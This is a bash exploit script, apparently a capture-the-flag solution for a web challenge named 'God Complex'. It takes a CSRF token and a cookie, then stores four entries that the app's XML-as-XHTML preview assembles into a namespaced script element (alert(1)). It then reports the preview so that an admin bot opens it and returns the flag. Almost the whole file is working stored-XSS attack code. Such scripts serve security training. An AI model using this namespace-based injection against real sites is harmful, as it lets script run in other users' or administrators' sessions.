#!/bin/bash
# SPDX-License-Identifier: BSD-3-Clause
PORT=30027

if [[ $1 == "local" ]]; then
  url='http://127.0.0.1:'$PORT
elif [[ $1 == "remote" ]] && [[ -z $2 ]]; then
  url='http://141.85.224.101:'$PORT
elif [[ $# -ne 2 ]]; then
  echo "Usage:"
  echo "$0 {local,remote}"
  echo "or"
  echo "$0 <ip> <port>"
  exit 1
else
  url='http://'$1':'$2
fi

echo "Start exploit for God Complex"
cookies=$(mktemp)
trap 'rm -f "$cookies"' EXIT

# Get a CSRF token and a player cookie.
csrf=$(curl -s -c "$cookies" "$url/" |
  grep -o 'name="csrfmiddlewaretoken" value="[^"]*"' |
  cut -d '"' -f 4)

# The preview is XML served as XHTML. Its hidden element is built from our
# last 4 entries: attribute name, attribute value, text and tag name. In
# this order they make <x:script xmlns:x="...xhtml">alert(1)</x:script>.
for entry in 'xmlns:x' 'http://www.w3.org/1999/xhtml' 'alert(1)' 'x:script'; do
  curl -s -o /dev/null -b "$cookies" -c "$cookies" "$url/" \
    -H "Referer: $url/" \
    --data-urlencode "csrfmiddlewaretoken=$csrf" \
    --data-urlencode "stored=$entry"
done

# Ask the admin to open our preview.
flag=$(curl -s -b "$cookies" -c "$cookies" "$url/report/" \
  -H "Referer: $url/report/" \
  --data-urlencode "csrfmiddlewaretoken=$csrf" |
  grep -o "SSS{[^}]*}")

echo "Flag is $flag"
echo "----------------------------"
[[ -n $flag ]]
